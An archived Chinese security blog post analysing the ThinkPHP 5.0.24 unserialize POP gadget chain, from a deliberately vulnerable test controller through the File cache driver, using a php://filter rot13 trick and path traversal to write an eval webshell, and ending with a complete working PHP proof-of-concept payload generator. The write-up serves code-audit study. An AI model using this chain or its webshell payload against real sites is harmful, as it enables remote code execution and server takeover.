---
title: v2ish1yan`s blog
author: v2ish1yan
blog_name: v2ish1yan | Personal Homepage
blog_url: https://v2ish1yan.github.io/
source_url: https://v2ish1yan.github.io/2024/04/04/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/thinkphp5.0.24%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E
published_at: '2024-04-04'
archived_at: '2027-01-01'
category: 01-web-security
tags:
- php
summary: Thinkphp 5.0.24反序列化漏洞学习
license: 版权归原作者所有
content_hash: sha256:e5b17c81e4b28889648cf8e1b5231396cd1760a7e0178fb4948f3bdf8405b216
---

> **原文标题**：v2ish1yan`s blog
> **作者 / 博客**：v2ish1yan（[v2ish1yan | Personal Homepage](https://v2ish1yan.github.io/)）
> **原文链接**：<https://v2ish1yan.github.io/2024/04/04/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/thinkphp5.0.24%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E>
> **发布日期**：2024-04-04 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 因为在审计某cms的时候遇到了，所以就再来学习一下

## 环境搭建

我这里是用phpstorm配合ubuntu虚拟机进行远程调试

直接使用composer安装

```bash
composer create-project --prefer-dist topthink/think=5.0.24 tp5
```

`composer.json`里为

```json
"require": {
    "php": ">=5.6.0",
    "topthink/framework": "5.0.24"
},
```

如果版本不对，修改一下，然后执行命令即可

```bash

```

然后自己搭建一个漏洞环境

[![image-20240402203249513](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404022032703.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404022032703.png "image-20240402203249513")

```php
<?php
namespace app\index\controller;
use think\Controller;

class Index extends Controller
{
    public function index()
    {

    }
    public function test(){
        $pop=request()->get("pop");
        unserialize($pop);
        return "pop!";
    }

}
```

访问路由为

```
http://192.168.91.39:8084/public/index.php/index/Index/test
```

[![image-20240402203311373](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404022033454.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404022033454.png "image-20240402203311373")

## POP链分析

对于路由那些我就不做解释了，具体的可以去看[官方手册](https://www.kancloud.cn/manual/thinkphp5)

### Windows::__destruct()

thinkphp5.0.24总共就4个`__destruct()`函数

[![image-20240402203659484](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404022036533.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404022036533.png "image-20240402203659484")

这里使用`thinkphp/library/think/process/pipes/Windows.php::__destruct()`来作为链子的起点

```php
public function __destruct()
{
    $this->close();
    $this->removeFiles();
}
```

跟进`removeFiles()`

```php
/**
     * 删除临时文件
     */
private function removeFiles()
{
    foreach ($this->files as $filename) {
        if (file_exists($filename)) {
            @unlink($filename);
        }
    }
    $this->files = [];
}
```

### Model::__toString()

这里的`file_exists()`是可以触发`__toString()`的，且`$this->files`是可控的，我们只需要找到能调用`__toString()`的类即可

[![image-20240402204021907](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404022040938.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404022040938.png "image-20240402204021907")

选用`thinkphp/library/think/Model.php::__toString()`，但是因为Model是抽象类，所以真正执行pop的时候，就需要使用其子类，其子类可以使用`thinkphp/library/think/model/Pivot.php`

```php
public function __toString()
{
    return $this->toJson();
}
```

跟进`toJson()`

```php
/**
     * 转换当前模型对象为JSON字符串
     * @access public
     * @param integer $options json参数
     * @return string
     */
public function toJson($options = JSON_UNESCAPED_UNICODE)
{
    return json_encode($this->toArray(), $options);
}
```

继续跟进`toArray()`，这里存在可以触发链子下一步的代码

```php
/**
     * 转换当前模型对象为数组
     * @access public
     * @return array
     */
public function toArray()
{
	.............//省略

    // 追加属性（必须定义获取器）
    if (!empty($this->append)) {
        foreach ($this->append as $key => $name) {
            if (is_array($name)) {
                // 追加关联对象属性
                $relation   = $this->getAttr($key);
                $item[$key] = $relation->append($name)->toArray();
            } elseif (strpos($name, '.')) {
                list($key, $attr) = explode('.', $name);
                // 追加关联对象属性
                $relation   = $this->getAttr($key);
                $item[$key] = $relation->append([$attr])->toArray();
            } else {
                $relation = Loader::parseName($name, 1, false);//用来处理名称的，无需理会
                if (method_exists($this, $relation)) {
                    $modelRelation = $this->$relation();
                    $value         = $this->getRelationData($modelRelation);
                    if (method_exists($modelRelation, 'getBindAttr')) {
                        $bindAttr = $modelRelation->getBindAttr();
                        if ($bindAttr) {
                            foreach ($bindAttr as $key => $attr) {
                                $key = is_numeric($key) ? $attr : $key;
                                if (isset($this->data[$key])) {
                                    throw new Exception('bind attr has exists:' . $key);
                                } else {
                                    $item[$key] = $value ? $value->getAttr($attr) : null;//此处$value的值为$this->parent的值，然后调用不存在的方法getAttr()从而触发__call()魔术方法
                                }
                            }
                            continue;
                        }
                    }
	.............//省略
        }
    }
    return !empty($item) ? $item : [];
}
```

这里会先foreach `$this->append`的值，且`$this->append`的值是可控的，所以我们需要将`$this->append`的值赋值为数组类型，最后会执行到`else {`语句里

他先判断本类中是否存在这个方法，并调用这个方法获取返回值，最后将获取的返回值传入`$this->getRelationData()`

然后再将`$this->getRelationData($modelRelation)`的值赋给`$value`

我们需要使用这个`$value`来触发pop链的下一步，因为在最下面有个`$value->getAttr($attr)`，利用这个来触发`thinkphp/library/think/console/Output.php`类的`__call()`魔术方法。而这个的`$value`的值是在`$this->getRelationData()`赋值的。所以先看这个函数

要进入这个函数，我们需要让传进去的参数`$modelRelation`可控

可以让`relation`的值为`getError`，即`$this->append=['1'=>'getError']`。从而调用这个方法，来返回我们可控的值

```php
/**
     * 返回模型的错误信息
     * @access public
     * @return string|array
     */
public function getError()
{
    return $this->error;
}
```

然后跟进`getRelationData()`

```php
/**
     * 获取关联模型数据
     * @access public
     * @param Relation        $modelRelation 模型关联对象
     * @return mixed
     * @throws BadMethodCallException
     */
protected function getRelationData(Relation $modelRelation)
{
    if ($this->parent && !$modelRelation->isSelfRelation() && get_class($modelRelation->getModel()) == get_class($this->parent)) {
        $value = $this->parent;
    } else {
        // 首先获取关联数据
        if (method_exists($modelRelation, 'getRelation')) {
            $value = $modelRelation->getRelation();
        } else {
            throw new BadMethodCallException('method not exists:' . get_class($modelRelation) . '-> getRelation');
        }
    }
    return $value;
}
```

这段代码可以知道，传入的参数需要是`Relation`类的对象，但因为`Relation`类是一个抽象类，所以我们传入的参数需要为他的子类。这里使用的是`thinkphp/library/think/model/relation/HasOne.php`

[![image-20240402210202658](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404022102706.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404022102706.png "image-20240402210202658")

[![image-20240402210208911](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404022102946.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404022102946.png "image-20240402210208911")

所以我们传入的参数为`HashOne`的对象

接下来，他会做出如下判断，我们需要同时满足才能成功让`$value`赋值

```php
if ($this->parent && !$modelRelation->isSelfRelation() && get_class($modelRelation->getModel()) == get_class($this->parent)){}
```

首先判断`$this->parent`是否存在，再执行`$modelRelation->isSelfRelation()`，要求其返回值为false

```php
/**
     * 当前关联是否为自关联
     * @access public
     * @return bool
     */
public function isSelfRelation()
{
    return $this->selfRelation;
}
```

然后执行`get_class($modelRelation->getModel())`且结果需要和`get_class($this->parent))`的值相同

跟进`$modelRelation->getModel()`

```php
/**
     * 获取当前的关联模型对象实例
     * @access public
     * @return Model
     */
public function getModel()
{
    return $this->query->getModel();
}
```

他会继续执行一个`getModel()`，这里的`$this->query`可控

上文写到`$this->parent`的类是`Output`，所以我们要找一个类的`getModel()`方法能够返回可控的值

这里找到的是`thinkphp/library/think/db/Query.php`类

```php
/**
     * 获取当前的模型对象实例
     * @access public
     * @return Model|null
     */
public function getModel()
{
    return $this->model;
}
```

所以为了成功赋值，我们通过以下步骤

1. 传入`$modelRelation`参数为`HasOne`类的实例
2. `$this->parent`的值为`Output`类的实例
3. `!$modelRelation->isSelfRelation()`的值为`true`
4. `$modelRelation`参数里成员`query`的值为`Query`类的实例
5. `Query`类的实例中，`model`的值为`Output`类的实例

到后面也有个判断，就是要让`$modelRelation->getBindAttr()`返回有值，随便设置一个值即可

`OneToOne`类的`getBindAttr`方法

```php
/**
     * 获取绑定属性
     * @access public
     * @return array
     */
public function getBindAttr()
{
    return $this->bindAttr;
}
```

### Output::__call()

最后走到`$value->getAttr($attr)`，来触发`Output`类的`__call`魔术方法

[![image-20240404100810766](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404041008959.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404041008959.png "image-20240404100810766")

跟进他的`__call()`方法

```php
public function __call($method, $args)
{
    if (in_array($method, $this->styles)) {
        array_unshift($args, $method);
        return call_user_func_array([$this, 'block'], $args);
    }

    if ($this->handle && method_exists($this->handle, $method)) {
        return call_user_func_array([$this->handle, $method], $args);
    } else {
        throw new Exception('method not exists:' . __CLASS__ . '->' . $method);
    }
}
```

在链子走到这里的时候，传入的`$method`值为`getAttr`，`$args`的值为上面`getBindAttr()`返回的数组元素

我们可以控制让`$this->styles`里的值有`getAttr`，然后就会通过`call_user_func_array`执行这个类的`block()`方法

```php
protected function block($style, $message)
{
    $this->writeln("<{$style}>{$message}</$style>");
}
```

跟进`writeln()`

```php
/**
     * 输出信息并换行
     * @param string $messages
     * @param int    $type
     */
public function writeln($messages, $type = self::OUTPUT_NORMAL)
{
    $this->write($messages, true, $type);
}
```

跟进`write()`

```php
/**
     * 输出信息
     * @param string $messages
     * @param bool   $newline
     * @param int    $type
     */
public function write($messages, $newline = false, $type = self::OUTPUT_NORMAL)
{
    $this->handle->write($messages, $newline, $type);
}
```

这里可以控制`$this->handle`的值来调用另一个类的`write()`方法

这里选择调用`thinkphp/library/think/session/driver/Memcached.php`类的`write()`方法，所以将`$this->handle`赋值为`thinkphp/library/think/session/driver/Memcached.php`类的对象

解释一下为什么要这样做。我们最终是要调用到`thinkphp/library/think/cache/driver/File.php::set()`方法，所以只要找到一个类`write()`方法能够控制对象调用`set()`方法即可

```php
/**
     * 写入Session
     * @access public
     * @param string $sessID
     * @param String $sessData
     * @return bool
     */
public function write($sessID, $sessData)
{
    return $this->handler->set($this->config['session_name'] . $sessID, $sessData, $this->config['expire']);
}
```

这里的`$this->handler`也是可控的，将其赋值为`thinkphp/library/think/cache/driver/File.php`类的对象来调用`File`类的`set()`方法

```php
/**
     * 写入缓存
     * @access public
     * @param string            $name 缓存变量名
     * @param mixed             $value  存储数据
     * @param integer|\DateTime $expire  有效时间（秒）
     * @return boolean
     */
public function set($name, $value, $expire = null)
{
    if (is_null($expire)) {
        $expire = $this->options['expire'];
    }
    if ($expire instanceof \DateTime) {
        $expire = $expire->getTimestamp() - time();
    }
    $filename = $this->getCacheKey($name, true);
    if ($this->tag && !is_file($filename)) {
        $first = true;
    }
    $data = serialize($value);
    if ($this->options['data_compress'] && function_exists('gzcompress')) {
        //数据压缩
        $data = gzcompress($data, 3);
    }
    $data   = "<?php\n//" . sprintf('%012d', $expire) . "\n exit();?>\n" . $data;
    $result = file_put_contents($filename, $data);
    if ($result) {
        isset($first) && $this->setTagItem($filename);
        clearstatcache();
        return true;
    } else {
        return false;
    }
}
```

接下来就是写入webshell的阶段了，可以发现，传入的值只有`$value`不可控，因为在最开始调用`__call()`的时候就没传值进去，所以传进来的`$value`值为空。其余两个的值，都是可以自己设置的

通过`file_put_contents($filename, $data)`来写入webshell，在写入之前，通过`$this->getCacheKey($name, true)`来对`$filename`做了处理

```php
/**
     * 取得变量的存储文件名
     * @access protected
     * @param  string $name 缓存变量名
     * @param  bool   $auto 是否自动创建目录
     * @return string
     */
protected function getCacheKey($name, $auto = false)
{
    $name = md5($name);
    if ($this->options['cache_subdir']) {
        // 使用子目录
        $name = substr($name, 0, 2) . DS . substr($name, 2);
    }
    if ($this->options['prefix']) {
        $name = $this->options['prefix'] . DS . $name;
    }
    $filename = $this->options['path'] . $name . '.php';
    $dir      = dirname($filename);

    if ($auto && !is_dir($dir)) {
        mkdir($dir, 0755, true);
    }
    return $filename;
}
```

简单来说，就是在不设置`$this->options['cache_subdir']`和`$this->options['prefix']`的情况下，返回的文件名为`$this->options['path']`的值拼接`$name`的值，再拼接 `.php`

那么到了写文件的地方，我们文件内容不可控，只能控制文件名，这有啥用？？不急，再往后看下面的代码

如果写入文件执行成功，那么他会执行`$this->setTagItem($filename)`

```php
/**
     * 更新标签
     * @access public
     * @param string $name 缓存标识
     * @return void
     */
protected function setTagItem($name)
{
    if ($this->tag) {
        $key       = 'tag_' . md5($this->tag);
        $this->tag = null;
        if ($this->has($key)) {
            $value   = explode(',', $this->get($key));
            $value[] = $name;
            $value   = implode(',', array_unique($value));
        } else {
            $value = $name;
        }
        $this->set($key, $value, 0);
    }
}
```

简单解释一下，在`$this->has($key)`返回为false的情况下，会将`$name`的值赋给`$value`，并再次执行一次`set()`方法

`$this->has()`就是查看是否有缓存，而我们第一次执行这个payload的时候，都是没有缓存的，所以可以默认为返回`false`

然后取`'tag_' . md5($this->tag)`的值作为传入`set()`方法的`$name`参数

看，在这里，我们再次执行`set()`方法，执行到`file_put_contents`的时候，其写入的内容就是我们第一次调用`set()`方法时传入的`$name`参数，即使前面有一步`$data = serialize($value);`，但是只要有`<?php ?>`标签，就可以执行php代码

那么接下来就还有个阻碍，我们写入的文件内容是这样拼接上去的

```php
$data   = "<?php\n//" . sprintf('%012d', $expire) . "\n exit();?>\n" . $data;
```

为了将`exit()`给去掉，我们可以使用php伪协议，来绕过`exit()`，具体原理可以看下面的文章

<https://www.leavesongs.com/PENETRATION/php-filter-magic.html>

[https://xz.aliyun.com/t/7457?time__1311=n4%2BxnD0G0%3Dit0QDkDcnDlhjmPxYTvBEOxgEbD](https://xz.aliyun.com/t/7457?time__1311=n4+xnD0G0=it0QDkDcnDlhjmPxYTvBEOxgEbD)

<https://www.anquanke.com/post/id/202510#h3-5>

这里使用rot13来进行绕过，在不开启短标签的情况下，就可以正常执行webshell

如果将$options[‘path’]设置为`php://filter/string.rot13/resource=<?cuc @riny($_TRG[1]);?>`

那么在生成webshell的时候，文件名就会为

[![image-20240404151919509](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404041519548.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404041519548.png "image-20240404151919509")

本地测试无法访问

[![image-20240404152004091](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404041520152.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404041520152.png "image-20240404152004091")

所以可以通过在文件名后面使用路径穿越来重命名webshell，使其文件名不会出现其他字符

所以将$options[‘path’]设置为`php://filter/string.rot13/resource=<?cuc @riny($_TRG[1]);?>/../a`

那么在第二次写文件的时候，就会执行下面的代码

```php
file_put_contents('php://filter/string.rot13/resource=<?cuc @riny($_TRG[1]);?>/../axxxxxxx.php',xxxxxxx')
```

生成的文件名就是`axxxxxxx.php`

这样就行正常访问了

[![image-20240404152443014](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404041524048.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404041524048.png "image-20240404152443014")

[![image-20240404152604699](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404041526766.png)](https://typero-1312563978.cos.ap-shanghai.myqcloud.com/typero/202404041526766.png "image-20240404152604699")

## POC

```php
<?php
namespace think\process\pipes {
    use think\model\Pivot;
    class Windows
    {
        private $files=[];

        public function __construct($files)
        {
            $this->files= [$files];
        }
    }
}
namespace think {
    abstract class Model{
        protected $append =[];
        protected $error = null;
        public $parent;

        function __construct($error, $parent)
        {
            $this->error = $error; //值为HasOne对象
            $this->parent = $parent;  // 值为Output对象
            $this->append = array('1'=>'getError');
        }
    }
}
namespace think\model {
    use think\Model;
    class Pivot extends Model
    {

        public function __construct($error,$parent)
        {
            parent::__construct($error,$parent);
        }
    }
}

namespace think\model\relation{
    class HasOne extends OneToOne {

    }
}
namespace think\model\relation {
    abstract class OneToOne
    {
        protected $query;
        protected $bindAttr=[];
        protected $selfRelation;

        public function __construct($query)
        {
            $this->query = $query;
            $this->bindAttr=['x'];
            $this->selfRelation=false;
        }

    }
}

namespace think\db{
    class Query{
        protected $model;
        public function __construct($model)
        {
            $this->model = $model;//值为Outout对象
        }
    }
}

namespace think\console{
    class Output{
        private $handle;
        protected $styles;
        function __construct($handle)
        {
            $this->styles = ['getAttr'];
            $this->handle =$handle; //$handle->think\session\driver\Memcached
        }

    }
}
namespace think\session\driver{
    class Memcached{
        protected $handler;
        public function __construct($handle)
        {
            $this->handler = $handle;//值为File对象
        }
    }
}

namespace think\cache\driver {
    class File
    {
        protected $options = [
            'path' => 'php://filter/string.rot13/resource=<?cuc @riny($_TRG[1]);?>/../a',
            'cache_subdir'=>"",
            'prefix'=>"",
            'data_compress'=>""
        ];
        protected $tag;//最后
        public function __construct()
        {
            $this->tag="aaa";
        }
    }
}
namespace {
    $File=new think\cache\driver\File();
    $Memcached=new think\session\driver\Memcached($File);
    $Output=new think\console\Output($Memcached);
    $Query=new think\db\Query($Output);
    $HashOne=new think\model\relation\HasOne($Query);
    $Pivot=new think\model\Pivot($HashOne,$Output);
    $Windows=new think\process\pipes\Windows($Pivot);
    echo urlencode(serialize($Windows));

}
```
